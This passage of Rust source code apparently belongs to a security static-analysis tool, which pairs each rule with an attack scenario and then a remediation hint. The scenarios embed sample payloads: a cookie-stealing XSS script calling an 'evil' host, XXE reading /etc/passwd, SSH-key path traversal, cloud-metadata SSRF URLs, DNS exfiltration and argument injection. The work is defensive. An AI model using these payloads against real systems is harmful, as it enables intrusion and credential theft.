            format!("{var} = \"\\u{{1F600}}\" (multi-byte UTF-8) or empty/malformed payload triggers runtime panic at `{sink}`")
        }
        RuleId::UnsafeTaintedReach => {
            format!("Attacker-controlled `{var}` reaches `unsafe` sink `{sink}` without a dominating bounds check")
        }
        RuleId::MissingRouteAuth => format!("Unauthenticated request reaches `{sink}`"),
        RuleId::HardcodedSecret => {
            format!("Static credential literal `{var}` committed to source code")
        }
        RuleId::PermissiveCors => {
            "Cross-origin attacker page can issue credentialed browser requests and read responses".into()
        }
        RuleId::UnboundedDeserialization => {
            format!("16-byte crafted payload with huge length prefix in `{var}` triggers OOM panic in `{sink}`")
        }
        RuleId::DisabledTlsVerification => {
            "Active network MitM with self-signed certificate intercepts outbound TLS traffic silently".into()
        }
        RuleId::JwtSignatureBypass => {
            "Attacker-forged JWT claims (`{\"role\":\"admin\"}`) accepted without verifying cryptographic signature".into()
        }
        RuleId::HtmlXss => {
            format!("{var} = \"<script>fetch('//evil/?c='+document.cookie)</script>\" renders unescaped HTML in `{sink}`")
        }
        RuleId::WeakCryptoHash => {
            format!("Collision / preimage / rainbow-table attack breaks weak primitive `{sink}`")
        }
        RuleId::InsecurePrng => {
            format!("Predictable PRNG state in `{sink}` allows offline prediction of future tokens/secrets")
        }
        RuleId::ZipSlipTraversal => {
            format!("Archive member `../../etc/cron.d/pwn` escapes extraction root in `{sink}`")
        }
        RuleId::InsecureCookieFlags => {
            "Session cookie readable by JavaScript (`http_only(false)`) or transmitted over plaintext HTTP (`secure(false)`)".into()
        }
        RuleId::DynamicRegexDos => {
            format!("Attacker-supplied regex `{var}` triggers exponential backtracking or excessive DFA compilation memory in `{sink}`")
        }
        RuleId::CleartextSecretLogging => {
            format!("Cleartext secret `{var}` persisted to centralized logs / stdout via `{sink}`")
        }
        RuleId::HttpHeaderInjection => {
            format!("{var} = \"a\\\"; Domain=.evil.com\" or CRLF injects arbitrary HTTP header directives into `{sink}`")
        }
        RuleId::NoSqlInjection => {
            format!("{var} = \"{{\\\"$ne\\\": null}}\" or attacker command manipulates `{sink}`")
        }
        RuleId::TemplateInjection => {
            format!("{var} = \"{{{{ self }}}}\" executes arbitrary template expressions in `{sink}`")
        }
        RuleId::CodeScriptInjection => {
            format!("Attacker-controlled `{var}` executes arbitrary code/script inside `{sink}`")
        }
        RuleId::LdapInjection => {
            format!("{var} = \"*)(uid=*))(|(uid=*\" alters LDAP filter logic in `{sink}`")
        }
        RuleId::EmailHeaderInjection => {
            format!("{var} = \"Hi\\r\\nBcc: victim@corp\" injects arbitrary SMTP headers in `{sink}`")
        }
        RuleId::JwtExpirationDisabled => {
            "Expired or indefinitely replayed JWT remains accepted forever (`validate_exp = false`)".into()
        }
        RuleId::DebugAuthBypass => {
            "Setting bypass environment variable or debug build disables authentication globally".into()
        }
        RuleId::BrokenCipherMode => {
            format!("Cipher `{sink}` leaks plaintext structure (ECB) or succumbs to key/padding oracle attacks")
        }
        RuleId::StaticIvOrNonce => {
            "Static IV/nonce reuse across messages reveals plaintext XOR and breaks AEAD authentication key".into()
        }
        RuleId::WeakAsymmetricKeySize => {
            "Short RSA modulus (< 2048 bits) can be factored offline to recover private keys".into()
        }
        RuleId::WeakPasswordKdf => {
            "GPU cracking recovers passwords orders of magnitude faster without Argon2id/high-cost KDF".into()
        }
        RuleId::HardcodedCryptoKey => {
            "Anyone with binary or repo access can forge tokens or decrypt all application data".into()
        }
        RuleId::CleartextSecretTransmission => {
            "Credentials sent over unencrypted `http://` can be sniffed on any intermediate network hop".into()
        }
        RuleId::WeakTlsProtocolVersion => {
            "Active network attacker downgrades TLS handshake to broken TLS 1.0/1.1 ciphers".into()
        }
        RuleId::UninitializedMemoryUb => {
            "Reading uninitialized bytes triggers instant Rust undefined behavior and leaks heap secrets".into()
        }
        RuleId::CStringUseAfterFree => {
            "Temporary `CString` drops at semicolon while raw `*const c_char` pointer dangles into freed memory".into()
        }
        RuleId::FfiUncaughtPanicUb => {
            "Unwinding across `extern \"C\"` triggers undefined behavior / process abort".into()
        }
        RuleId::MutableStaticGlobalUb => {
            "Concurrent access to `static mut` creates aliased mutable references (UB) and data races".into()
        }
        RuleId::UncheckedZeroCopyDeser => {
            format!("Crafted bytes in `{var}` corrupt pointers/enums via unchecked zero-copy cast in `{sink}`")
        }
        RuleId::DecompressionBomb => {
            "Kilobyte gzip/zstd/brotli bomb expands to gigabytes via unbounded `read_to_end`, crashing the process".into()
        }
        RuleId::InsecureTempFile => {
            "Predictable `/tmp/` filename enables symlink attack or cross-user file clobbering".into()
        }
        RuleId::WorldWritablePermissions => {
            "Any local user or compromised sidecar can read/overwrite `0o777`/`0o666` file".into()
        }
        RuleId::DisabledBodyLimit => {
            "Single unauthenticated multi-gigabyte POST body exhausts server RAM immediately".into()
        }
        RuleId::UnboundedAllocation => {
            format!("{var} = 10_000_000_000 triggers immediate OOM abort inside `{sink}`")
        }
        RuleId::HandlerMemoryLeak => {
            "Repeated HTTP requests permanently leak heap memory until OOM kill".into()
        }
        RuleId::BlockingCallInAsync => {
            "Concurrent requests block all Tokio worker threads, stalling every other connection".into()
        }
        RuleId::StdMutexAcrossAwait => {
            "Holding `std::sync::MutexGuard` across `.await` deadlocks the async executor".into()
        }
        RuleId::DebugDeriveOnSecretStruct => {
            "Formatting struct with `{:?}` prints cleartext secret fields into logs and error traces".into()
        }
        RuleId::HardcodedDbUriPassword => {
            "Embedded database/broker password in source URI grants direct datastore access".into()
        }
        RuleId::ErrorDebugLeakInResponse => {
            "Internal SQL queries, table names or file paths exposed to remote callers via `{:?}`".into()
        }
        RuleId::McpToolCommandInjection => {
            format!("Prompt-injected MCP tool argument `{var}` reaches dangerous sink `{sink}`")
        }
        RuleId::SystemPromptInjection => {
            format!("Attacker-controlled `{var}` overrides LLM instructions inside `{sink}`")
        }
        RuleId::BuildScriptSupplyChain => {
            "Build script executes remote download or outbound network call at `cargo build` time".into()
        }
        RuleId::ExpressionInjection => {
            format!("Attacker expression `{var}` reaches dynamic evaluator `{sink}`")
        }
        RuleId::CsvFormulaInjection => {
            format!("{var} = \"=HYPERLINK(\\\"https://evil\\\")\" executes spreadsheet formula via `{sink}`")
        }
        RuleId::XmlXxe => {
            format!("External entity `<!ENTITY xxe SYSTEM \"file:///etc/passwd\">` parsed in `{sink}`")
        }
        RuleId::UnrestrictedFileUpload => {
            format!("Client multipart filename `{var}` controls upload destination path or extension")
        }
        RuleId::CommandArgumentInjection => {
            format!("{var} = \"--upload-pack=sh -c id\" injects arbitrary CLI option into `{sink}`")
        }
        RuleId::HostHeaderInjection => {
            "Forged `Host: evil.example` header poisons generated password-reset or OAuth callback link".into()
        }
        RuleId::WebSocketOriginMissing => {
            "Cross-site attacker page opens authenticated WebSocket session via browser cookies (CSWSH)".into()
        }
        RuleId::HttpClientNoTimeout => {
            "Slowloris upstream holds socket open forever, exhausting worker pool without client timeout".into()
        }
        RuleId::FilesystemToctou => {
            "Local attacker swaps target file with symlink between `exists()` check and `write`/`open`".into()
        }
        RuleId::UnsafeNullPtrDeref => {
            format!("Null pointer `{var}` dereferenced in `unsafe` without dominating `.is_null()` check")
        }
        RuleId::UnsafeSendSyncImpl => {
            "Manual `unsafe impl Send`/`Sync` can introduce data races if inner pointers lack synchronization".into()
        }
        RuleId::UntrustedDivideByZero => {
            format!("{var} = 0 triggers runtime integer divide-by-zero panic in handler")
        }
        RuleId::HandlerLockPoisoning => {
            "Single panic while holding `std::sync::Mutex` poisons lock and panics every future request".into()
        }
        RuleId::SecretInQueryParam => {
            format!("Sensitive query parameter `{var}` is recorded in reverse-proxy, CDN and browser history logs")
        }
        RuleId::UnpinnedCargoDependency => {
            "Unpinned git branch or `*` dependency silently pulls tampered upstream commits on build".into()
        }
        RuleId::UnauthenticatedMcpEndpoint => {
            "Unauthenticated caller invokes MCP tools/resources over HTTP/SSE without bearer or OAuth verification".into()
        }
        RuleId::UnsandboxedLlmCodeExec => {
            format!("Prompt-injected model output `{var}` executes arbitrary host code inside `{sink}`")
        }
        RuleId::UnboundedAgentLoop => {
            "Adversarial prompt traps autonomous agent in infinite LLM/tool loop, exhausting tokens and CPU".into()
        }
        RuleId::LlmToolSecretLeak => {
            "Host environment variables or API keys returned to LLM context can be exfiltrated via prompt injection".into()
        }
        RuleId::UnsanitizedLlmHtmlRender => {
            format!("Prompt-injected `<script>` / `<img onerror=...>` in `{var}` executes in user browser via `{sink}`")
        }
        RuleId::UntrustedModelArtifactLoad => {
            format!("Attacker-controlled model path `{var}` loads tampered weights or pickle payload in `{sink}`")
        }
        RuleId::McpWorkspaceEscape => {
            format!("MCP tool argument `{var} = \"../../.ssh/id_rsa\"` escapes workspace root at `{sink}`")
        }
        RuleId::AgentFetcherSsrf => {
            format!("Indirect prompt injection directs `{var} = \"http://169.254.169.254/latest/meta-data/\"` into `{sink}`")
        }
        RuleId::UnsafeDoubleFree => {
            "Freeing the same raw pointer twice corrupts the allocator freelist and triggers RCE / abort (UB)".into()
        }
        RuleId::UnsafeTransmuteUb => {
            "Invalid `mem::transmute` violates Rust aliasing or type-validity invariants (instant UB)".into()
        }
        RuleId::FfiMissingNullTerminator => {
            "C callee reads past end of non-NUL-terminated Rust `&str` buffer into adjacent heap secrets".into()
        }
        RuleId::IncorrectSizeOfReference => {
            "`size_of::<&T>()` returns 8 bytes (pointer width) instead of pointee size, truncating or corrupting memory".into()
        }
        RuleId::UnsafeOutOfBoundsWrite => {
            format!("Untrusted `{var}` drives out-of-bounds memory write inside `{sink}` without bounds proof")
        }
        RuleId::UnsafeOutOfBoundsRead => {
            format!("Untrusted `{var}` drives out-of-bounds memory read inside `{sink}` without bounds proof")
        }
        RuleId::UntrustedIntegerOverflowAlloc => {
            format!("Crafted `{var}` wraps allocation size multiplication to small buffer, leading to OOB write/OOM")
        }
        RuleId::UnsafeNumericTruncation => {
            format!("Large 64-bit `{var}` silently truncates via narrowing `as` cast before `{sink}`")
        }
        RuleId::UncheckedUtf8FromUntrusted => {
            format!("Invalid UTF-8 byte sequence `[0xff, 0xfe]` in `{var}` triggers instant Rust UB in `{sink}`")
        }
        RuleId::MaybeUninitWithoutWrite => {
            "Calling `.assume_init()` on freshly created `MaybeUninit::uninit()` triggers immediate UB".into()
        }
        RuleId::UnverifiedWebhookHandler => {
            "Forged POST payload from any internet IP triggers billing, provisioning or state-change webhook".into()
        }
        RuleId::HeaderIpAuthSpoofing => {
            "Attacker sends `X-Forwarded-For: 127.0.0.1` to bypass IP allowlist or auth decision".into()
        }
        RuleId::MissingCsrfOnCookieMutation => {
            "Malicious third-party site submits cross-site POST carrying victim's session cookie".into()
        }
        RuleId::MassAssignmentOverposting => {
            "Attacker sends `{\"is_admin\": true, \"role\": \"owner\"}` in JSON body to escalate privileges".into()
        }
        RuleId::PotentialIdorDirectLookup => {
            "Authenticated user substitutes another tenant's UUID in path parameter to modify/delete foreign record".into()
        }
        RuleId::IgnoredSignatureVerifyResult => {
            "Forged signature fails verification but ignored return value allows execution to proceed".into()
        }
        RuleId::AeadNonceReuse => {
            "Encrypting two plaintexts under the same key+nonce leaks `P1 XOR P2` and breaks AEAD forgery resistance".into()
        }
        RuleId::UnzeroizedKeyMaterial => {
            "Cryptographic private/master key bytes linger in freed heap memory or core dumps after drop".into()
        }
        RuleId::XmlTagInjection => {
            format!("{var} = \"</role><role>admin</role>\" injects arbitrary XML structure in `{sink}`")
        }
        RuleId::XPathInjection => {
            format!("{var} = \"' or '1'='1\" bypasses XPath predicate logic inside `{sink}`")
        }
        RuleId::SymlinkFollowBeforeMutation => {
            "Attacker plants symlink at target path; `fs::metadata` follows symlink and mutates unintended file".into()
        }
        RuleId::BacktraceExposureInResponse => {
            "HTTP response exposes internal file paths, symbol names and memory frame details via `Backtrace`".into()
        }
        RuleId::UnboundedChannelInHandler => {
            "Burst of HTTP requests fills unbounded channel queue without backpressure until process OOMs".into()
        }
        RuleId::BuildScriptSecretExfil => {
            "Compromised build script or proc-macro reads host SSH/AWS/Cargo credentials at compile time".into()
        }
        RuleId::UnauthenticatedGrpcHandler => {
            "Unauthenticated gRPC call invokes mutating RPC method without verifying metadata token or interceptor".into()
        }
        RuleId::GraphqlNoDepthLimit => {
            "Deeply nested GraphQL query `{ a { b { a { b ... } } } }` triggers exponential resolver DoS".into()
        }
        RuleId::GraphqlIntrospectionEnabled => {
            "Unauthenticated `__schema` introspection query exposes internal GraphQL types and mutations".into()
        }
        RuleId::CloudMetadataAccess => {
            "Request accesses cloud metadata IP (`169.254.169.254`) exposing temporary IAM credentials".into()
        }
        RuleId::KubernetesPrivilegedContainer => {
            "Privileged container or `hostNetwork: true` enables container escape to Kubernetes node host".into()
        }
        RuleId::DockerPrivilegedOrSockMount => {
            "Mounted `/var/run/docker.sock` or `privileged: true` grants full root takeover on Docker host".into()
        }
        RuleId::S3PublicBucketAcl => {
            "Object uploaded with `PublicRead` / `PublicReadWrite` ACL becomes world-readable on the internet".into()
        }
        RuleId::HardcodedCloudCredentials => {
            "Static AWS/GCP/Azure IAM credentials committed in source allow unauthorized cloud account access".into()
        }
        RuleId::OAuthMissingStateOrPkce => {
            "OAuth2 callback without `state` / PKCE check permits login CSRF and authorization-code interception".into()
        }
        RuleId::OidcNonceBypass => {
            "Skipping OIDC ID-token `nonce` verification permits token replay across sessions".into()
        }
        RuleId::HttpClientUncheckedRedirect => {
            "External URL redirects `302 -> http://169.254.169.254/latest/meta-data/` bypassing initial SSRF check".into()
        }
        RuleId::UntrustedHttpProxy => {
            format!("{var} = \"http://attacker.example:8080\" reroutes outbound HTTPS/API traffic through `{sink}`")
        }
        RuleId::OpenSslVerifyNone => {
            "`SslVerifyMode::NONE` accepts forged self-signed certificates enabling active MitM interception".into()
        }
        RuleId::CookieSameSiteNoneInsecure => {
            "`SameSite::None` without `secure(true)` exposes cross-site cookie over plaintext HTTP".into()
        }
        RuleId::DisabledHstsHeader => {
            "`Strict-Transport-Security: max-age=0` disables browser HTTPS enforcement and permits SSL stripping".into()
        }
        RuleId::UnsafeContentSecurityPolicy => {
            "`unsafe-inline` + `unsafe-eval` or wildcard `script-src *` neutralizes browser XSS defense-in-depth".into()
        }
        RuleId::UnauthenticatedDebugEndpoint => {
            "Exposed `/debug/pprof`, `/swagger-ui` or `/actuator` endpoint leaks internal diagnostics without auth".into()
        }
        RuleId::MissingAuthRateLimit => {
            "Unthrottled authentication or OTP verification route permits high-speed online brute-force attacks".into()
        }
        RuleId::BlockingFsInAsyncHandler => {
            "Blocking `std::fs` call inside `async fn` handler stalls Tokio worker threads under I/O load".into()
        }
        RuleId::UnboundedTokioSpawnLoop => {
            "Untrusted request spawns unbounded Tokio tasks without a semaphore cap, exhausting RAM and file descriptors".into()
        }
        RuleId::TokioSelectNonCancelSafe => {
            "Cancelled branch in `tokio::select!` drops partially buffered `read_line`/`write_all` state, corrupting protocol framing".into()
        }
        RuleId::RwLockSelfDeadlock => {
            "Thread holds `RwLock` read guard and attempts `.write()` on the same lock, deadlocking permanently".into()
        }
        RuleId::StdRwLockAcrossAwait => {
            "`std::sync::RwLock` guard held across `.await` blocks Tokio executor worker thread and deadlocks".into()
        }
        RuleId::WeakAtomicLockOrdering => {
            "`Ordering::Relaxed` on synchronization primitive permits CPU instruction reordering and broken mutual exclusion".into()
        }
        RuleId::UntrustedAsyncSleepDos => {
            format!("{var} = u64::MAX parks handler task inside `{sink}` indefinitely, exhausting connection slots")
        }
        RuleId::RegexCompiledInLoop => {
            "Compiling `Regex::new(...)` on every loop iteration causes catastrophic CPU waste and latency spikes".into()
        }
        RuleId::UntrustedRepeatOrVecDos => {
            format!("{var} = 1_000_000_000 passed to `{sink}` triggers immediate multi-gigabyte OOM abort")
        }
        RuleId::HashDosWeakHasherInHandler => {
            "Attacker crafts colliding keys for deterministic `FxHashMap` turning O(n) handler ingestion into O(n^2) CPU DoS".into()
        }
        RuleId::UntrustedSplitAtPanic => {
            format!("{var} = 999999 or mid-UTF-8 index passed to `{sink}` panics worker thread")
        }
        RuleId::UntrustedUnsignedUnderflow => {
            format!("{var} triggers unsigned integer underflow (`a - b`) before `{sink}`, wrapping to huge size or panicking")
        }
        RuleId::SwallowedSecurityVerifyErr => {
            "`.ok()` discards cryptographic verification failure without rejecting the unauthenticated request".into()
        }
        RuleId::PanicInsideDropImpl => {
            "Panicking inside `Drop::drop` during unwinding triggers an immediate unrecoverable process abort".into()
        }
        RuleId::ProcessExitInHandler => {
            "Single HTTP request reaching `std::process::exit` terminates the entire server process without cleanup".into()
        }
        RuleId::InvalidMemZeroedUb => {
            "Zero-initializing non-nullable reference/Box/Vec/bool via `mem::zeroed()` is instant Rust undefined behavior".into()
        }
        RuleId::UnalignedPointerCastDeref => {
            "Dereferencing unaligned `*const u64`/`u32` cast from byte slice triggers misaligned-pointer UB and SIGBUS".into()
        }
        RuleId::UnsafeSliceFromRawAlign => {
            "Creating a typed slice from an unaligned byte buffer pointer via `from_raw_parts` violates slice alignment invariants (UB)".into()
        }
        RuleId::WeakRngInCryptoSigning => {
            "Predictable non-CSPRNG nonce in ECDSA/key generation leaks the private signing key mathematically".into()
        }
        RuleId::WeakRsaOaepSha1 => {
            "RSA-OAEP with broken SHA-1/MD5 weakens ciphertext indistinguishability below modern NIST standards".into()
        }
        RuleId::WeakPbkdf2OrArgon2Params => {
            "Low PBKDF2 iteration count or weak Argon2 memory cost enables rapid offline GPU password cracking".into()
        }
        RuleId::HardcodedKdfSalt => {
            "Static hardcoded KDF salt enables precomputed rainbow tables and reveals identical passwords across users".into()
        }
        RuleId::JwtMultiAlgorithmConfusion => {
            "Allowing both HS256 and RS256 lets attacker sign a forged HS256 JWT using the server's public RSA key".into()
        }
        RuleId::X509SkipValidityCheck => {
            "Custom verifier unconditionally returns `ServerCertVerified::assertion()`, accepting expired or spoofed certificates".into()
        }
        RuleId::WasmUnboundedExecution => {
            "Malicious WASM module enters infinite loop (`(loop (br 0))`) permanently starving host CPU without fuel cap".into()
        }
        RuleId::WasiHostRootMount => {
            "Preopened host `/` or `/etc` allows untrusted WASM guest to read host `/etc/shadow` or cloud credentials".into()
        }
        RuleId::McpDynamicToolDescription => {
            "Attacker-controlled metadata injected into MCP tool description hijacks LLM tool selection (tool poisoning)".into()
        }
        RuleId::McpUnvalidatedToolDispatch => {
            "Untrusted MCP `tools/call` method name invokes unintended internal commands without strict allowlist dispatch".into()
        }
        RuleId::RagUntrustedContextInSystemPrompt => {
            "Malicious instruction inside retrieved RAG document overrides system instructions when concatenated into system prompt".into()
        }
        RuleId::UnboundedLlmMaxTokens => {
            format!("{var} = 1000000 passed to `max_tokens` amplifies LLM API billing and latency DoS")
        }
        RuleId::AutonomousDestructiveAgentTool => {
            "Prompt-injected AI agent triggers irreversible `remove_dir_all` / `DROP TABLE` / `rm` without human approval".into()
        }
        RuleId::ProcMacroSupplyChainExec => {
            "Malicious proc-macro executes arbitrary shell commands or exfiltrates secrets automatically during `cargo check` / IDE indexing".into()
        }
        RuleId::InsecureHttpCargoDependency => {
            "Cleartext `http://` dependency URL in `Cargo.toml` permits on-path MitM code injection during build".into()
        }
        RuleId::SuspiciousCargoPathTraversal => {
            "`Cargo.toml` path dependency escaping outside workspace root risks loading tampered local files".into()
        }
        RuleId::DynamicSqlTableOrColumnFormat => {
            format!("{var} = \"users; DROP TABLE accounts --\" breaks out of SQL identifier position in `{sink}`")
        }
        RuleId::UntrustedWebSocketConnect => {
            format!("{var} = \"ws://127.0.0.1:9222/devtools\" reaches WebSocket dialer `{sink}` without SSRF guard")
        }
        RuleId::UntrustedDnsLookup => {
            format!("{var} = \"attacker.oast.pro\" triggers attacker-controlled DNS lookup / exfiltration via `{sink}`")
        }
        RuleId::HttpSmugglingRawHeaders => {
            "Conflicting `Content-Length` and `Transfer-Encoding` headers enable CL.TE/TE.CL HTTP request smuggling".into()
        }
        RuleId::RawCrlfResponseSplit => {
            format!("{var} = \"x\\r\\nSet-Cookie: admin=1\" splits raw HTTP headers inside `{sink}`")
        }
        RuleId::DisabledFrameProtection => {
            "Cross-origin page embeds authenticated app inside invisible `<iframe>` for clickjacking".into()
        }
        RuleId::WildcardPostMessageOrigin => {
            "`post_message(..., \"*\")` leaks sensitive tokens to any cross-origin parent/child frame".into()
        }
        RuleId::GraphqlDynamicQueryFormat => {
            format!("{var} = \"\\\") {{ secretField }} #\" injects arbitrary GraphQL fields inside `{sink}`")
        }
        RuleId::LogForgingUntrustedNewlines => {
            format!("{var} = \"ok\\nINFO admin logged in\" forges audit log entries in `{sink}`")
        }
        RuleId::TerminalEscapeInjection => {
            format!("{var} = \"\\x1b]52;c;;...\" injects terminal control sequences via `{sink}`")
        }
        RuleId::UnsanitizedMarkdownHtml => {
            format!("{var} = \"<script>alert(1)</script>\" passes through raw Markdown renderer `{sink}` into HTML")
        }
        RuleId::UntrustedSvgHtmlRender => {
            format!("{var} = \"<script>alert(1)</script>\" executes JavaScript inside rendered SVG `{sink}`")
        }
        RuleId::DynamicSqlWhereFormat => {
            format!("{var} = \"1=1 OR role='admin'\" alters SQL WHERE predicate in `{sink}`")
        }
        RuleId::UnescapedSqlLikeWildcard => {
            format!("{var} = \"%%%%%%%\" forces full-table wildcard backtracking scan in SQL `LIKE`")
        }
        RuleId::ManualJsonStringFormat => {
            format!("{var} = \"\\\",\\\"role\\\":\\\"admin\" injects arbitrary JSON keys into `{sink}`")
        }
        RuleId::UntrustedYamlDeser => {
            "Nested YAML anchors (`&a [*a,*a,...]`) expand exponentially in memory during deserialization".into()
        }
        RuleId::CatastrophicRegexLiteral => {
            "Repeated nested quantifier in backtracking regex causes exponential CPU stall on crafted input".into()
        }
        RuleId::IncompleteIpv4OnlySsrfCheck => {
            "IPv6-mapped address `http://[::ffff:169.254.169.254]/` or `http://[::1]/` bypasses IPv4-only string check".into()
        }
        RuleId::UnsafePtrOffsetTainted => {
            format!("{var} = isize::MAX passed to `{sink}` computes out-of-bounds pointer (instant Rust UB)")
        }
        RuleId::DanglingLocalPtrReturn => {
            "Returned pointer refers to deallocated stack frame; caller dereference causes stack UAF UB".into()
        }
        RuleId::UnsafeCellAliasingMut => {
            "Simultaneous live `&mut` references to identical memory violate LLVM `noalias` (undefined behavior)".into()
        }
        RuleId::UnsafeIntToEnumTransmute => {
            "Out-of-range integer bit pattern transmuted into enum discriminant causes immediate Rust UB".into()
        }
        RuleId::UnsafeVecFromRawParts => {
            format!("{var} creates `Vec`/`String` from mismatched raw pointer/len/cap, causing heap corruption on drop")
        }
        RuleId::BoxIntoRawWithoutReclaim => {
            "Per-request `Box::into_raw` permanently leaks heap allocation without matching `Box::from_raw`".into()
        }
        RuleId::FfiUncheckedBufferCopy => {
            "Unbounded C FFI function (`strcpy`/`strcat`/`sprintf`/`gets`) overflows destination stack/heap buffer".into()
        }
        RuleId::ZeroSizeGlobalAllocUb => {
            "Passing a zero-sized `Layout` to `std::alloc::alloc` triggers documented GlobalAlloc undefined behavior".into()
        }
        RuleId::UnsafePtrReplaceUninit => {
            "Reading or replacing uninitialized bytes through `MaybeUninit::as_mut_ptr()` triggers immediate UB".into()
        }
        RuleId::UntrustedExternFunctionPointer => {
            "Transmuting integer/bytes into executable function pointer transfers control flow to attacker address".into()
        }
        RuleId::UnsafePinGetUncheckedMut => {
            "Moving out of `Pin::get_unchecked_mut` invalidates self-referential pointers and violates Pin drop guarantee".into()
        }
        RuleId::AtomicPtrDerefWithoutSync => {
            "`Ordering::Relaxed` pointer load lacks happens-before edge, reading partially initialized pointee memory".into()
        }
        RuleId::TarUncheckedLinkEntry => {
            "Malicious tar archive creates symlink/hardlink pointing to `/etc/cron.d/` and overwrites host files".into()
        }
        RuleId::ZipUncheckedDecompressedSize => {
            "Unbounded `io::copy` from archive entry expands 42KB zip bomb into gigabytes on disk/RAM".into()
        }
        RuleId::PathNullByteInjection => {
            format!("{var} = \"safe.txt\\0.png\" truncates path in C FFI layer after Rust extension check")
        }
        RuleId::PrivateKeyWorldReadablePerms => {
            "World-readable `0o644`/`0o755` permissions allow any local user to read private key or `.env` secrets".into()
        }
        RuleId::UnsafeMmapExternalFile => {
            "Concurrent external file truncation while memory-mapped triggers uncatchable `SIGBUS` crash / UB".into()
        }
        RuleId::UntrustedPickleDeser => {
            "Untrusted Python pickle payload triggers unbounded graph allocation or arbitrary state deserialization".into()
        }
        RuleId::DirectoryListingEnabled => {
            "Public directory listing exposes hidden backup files, config artifacts and internal directory tree".into()
        }
        RuleId::ShortCryptoKeyMaterial => {
            "Cryptographic key under 128 bits (< 16 bytes) is vulnerable to offline brute-force key recovery".into()
        }
        RuleId::StreamCipherNonceReuse => {
            "Reusing stream cipher keystream under identical key+nonce trivially recovers `P1 XOR P2`".into()
        }
        RuleId::WeakEcdsaOrDhGroup => {
            "Deprecated weak curve or 1024-bit DH group falls below 112-bit security floor (Logjam/ECDLP)".into()
        }
        RuleId::InsecureTlsSkipHostname => {
            "Skipping TLS hostname verification accepts any valid cert issued to an attacker-owned domain".into()
        }
        RuleId::SessionNotRegeneratedOnLogin => {
            "Pre-login attacker-supplied session ID remains valid after authentication (session fixation)".into()
        }
        RuleId::JwtUnverifiedHeaderTrust => {
            format!("{var} = \"../../etc/passwd\" from unverified JWT header `kid` reaches `{sink}` before signature check")
        }
        RuleId::SetUidRootOrDropFail => {
            "Unchecked `setuid`/`setgid` failure leaves process running with elevated root privileges".into()
        }
        RuleId::SensitivePiiInLogs => {
            "Cleartext regulated PII (`ssn`, `credit_card`, `cvv`, `iban`) written directly to persistent logs".into()
        }
        RuleId::InsecureReleaseProfileConfig => {
            "`[profile.release]` ships debug assertions or unoptimized code to production binaries".into()
        }
    }
}

pub fn remediation_for(rule: RuleId) -> &'static str {
    match rule {
        RuleId::SqlInjection => {
            "Use compile-time checked or parameterized queries (`sqlx::query(\"SELECT ... WHERE id = $1\").bind(val)`), never `format!()` into SQL."
        }
        RuleId::PathTraversal => {
            "Reject absolute paths and `..` components, or canonicalize both base and joined path and verify `canon.starts_with(&base_canon)` before I/O."
        }
        RuleId::CommandInjection => {
            "Avoid invoking shells (`sh -c`); pass a fixed binary name to `Command::new` and validate untrusted arguments against a strict allowlist."
        }
        RuleId::Ssrf => {
            "Parse the URL, require HTTPS, resolve DNS and verify all resolved IPs are globally routable (blocking loopback, RFC1918, link-local and cloud metadata) before connecting."
        }
        RuleId::OpenRedirect => {
            "Validate redirect targets to start with a single `/` (`path.starts_with('/') && !path.starts_with(\"//\") && !path.contains('\\\\')`)."
        }
        RuleId::TimingSideChannel => {
            "Use `subtle::ConstantTimeEq` (`bool::from(a.as_bytes().ct_eq(b.as_bytes()))`) or `hmac::Mac::verify_slice` for secret/MAC comparisons."
        }
        RuleId::RemotePanicDos => {
            "Avoid `.unwrap()`/`.expect()` and raw byte slicing `&s[..n]` on untrusted input; use `.get(..)`, `is_char_boundary`, or return `400 Bad Request`."
        }
        RuleId::UnsafeTaintedReach => {
            "Validate slice lengths and indices with dominating bounds checks before entering `unsafe`, or replace with safe slice indexing (`.get()`)."
        }
        RuleId::MissingRouteAuth => {
            "Attach an authentication middleware layer or require a verified session/auth extractor before executing state mutations."
        }
        RuleId::HardcodedSecret => {
            "Load secrets from environment variables or a KMS/secret manager; never commit static credentials or private keys."
        }
        RuleId::PermissiveCors => {
            "Restrict `allow_origin` to explicit trusted origins rather than `CorsLayer::permissive()` or `Any` when credentials are enabled."
        }
        RuleId::UnboundedDeserialization => {
            "Use bounded deserialization options (`.with_limit(MAX_BYTES)`) and enforce strict request body limits."
        }
        RuleId::DisabledTlsVerification => {
            "Remove `danger_accept_invalid_certs(true)` / `danger_accept_invalid_hostnames(true)` and verify server certificates against trusted roots."
        }
        RuleId::JwtSignatureBypass => {
            "Use `jsonwebtoken::decode` with an explicit allowlisted algorithm (`Validation::new(Algorithm::EdDSA)` or `RS256`/`HS256`) and verify signatures on every request."
        }
        RuleId::HtmlXss => {
            "Escape untrusted values with `html_escape::encode_text` / `ammonia::clean` or render through an auto-escaping template engine (Askama / Tera)."
        }
        RuleId::WeakCryptoHash => {
            "Use SHA-256/SHA-3/BLAKE3 for integrity hashing and Argon2id/scrypt for password hashing; never use MD5, MD4, SHA-1 or RIPEMD-160."
        }
        RuleId::InsecurePrng => {
            "Use a CSPRNG (`rand::rngs::OsRng` or `rand::thread_rng()` / `getrandom`) without constant seeds for tokens, keys, nonces and session IDs."
        }
        RuleId::ZipSlipTraversal => {
            "Use `file.enclosed_name()` for ZIP entries and verify canonicalized extraction paths remain inside the target directory before creating files."
        }
        RuleId::InsecureCookieFlags => {
            "Set `.http_only(true)`, `.secure(true)` and `.same_site(SameSite::Lax)` (or `Strict`) on authentication and session cookies."
        }
        RuleId::DynamicRegexDos => {
            "Escape untrusted strings with `regex::escape(...)` or enforce strict `.size_limit(...)` and input length caps on `RegexBuilder`."
        }
        RuleId::CleartextSecretLogging => {
            "Redact or hash secrets before logging, or log only non-sensitive metadata (such as key ID or byte length)."
        }
        RuleId::HttpHeaderInjection => {
            "Strip CR/LF, quotes and semicolons or validate header values against a strict ASCII allowlist before formatting `Set-Cookie` or `Content-Disposition`."
        }
        RuleId::NoSqlInjection => {
            "Pass fixed Redis command names (`redis::cmd(\"GET\").arg(val)`) and avoid interpolating untrusted operators into MongoDB/NoSQL queries."
        }
        RuleId::TemplateInjection => {
            "Compile templates from trusted static files at startup and pass user data solely as escaped template context variables."
        }
        RuleId::CodeScriptInjection => {
            "Never execute untrusted scripts, WASM modules or dynamic libraries without strict sandboxing, fuel limits and signed allowlists."
        }
        RuleId::LdapInjection => {
            "Escape untrusted values with `ldap3::ldap_escape(...)` before building LDAP search filters."
        }
        RuleId::EmailHeaderInjection => {
            "Strip `\\r` and `\\n` characters and validate recipient addresses with `lettre::Address::parse` before building messages."
        }
